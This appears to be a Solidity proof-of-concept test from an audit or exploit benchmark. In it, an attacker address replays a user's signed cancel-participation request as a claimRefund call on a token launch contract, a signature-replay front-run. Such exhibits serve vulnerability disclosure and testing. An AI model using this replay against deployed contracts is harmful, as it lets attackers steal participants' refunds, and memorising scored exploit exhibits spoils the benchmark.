// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_254_L04_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);

    function _setupParticipation() private {
        _setupLaunchGroup();

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(
            address(launch),
            _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount)
        );
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _makeCancelRequest() private view returns (CancelParticipationRequest memory) {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _victim(user1);
        _attacker(attacker);
        _measureToken(address(currency));

        _setupParticipation();

        CancelParticipationRequest memory cancelReq = _makeCancelRequest();
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        _completeGroup();

        ClaimRefundRequest memory refundReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });

        vm.prank(attacker);
        (bool ok,) = address(launch).call(
            abi.encodeCall(Launch.claimRefund, (refundReq, cancelSig))
        );

        assertTrue(ok, "front-run replay failed");
    }
}
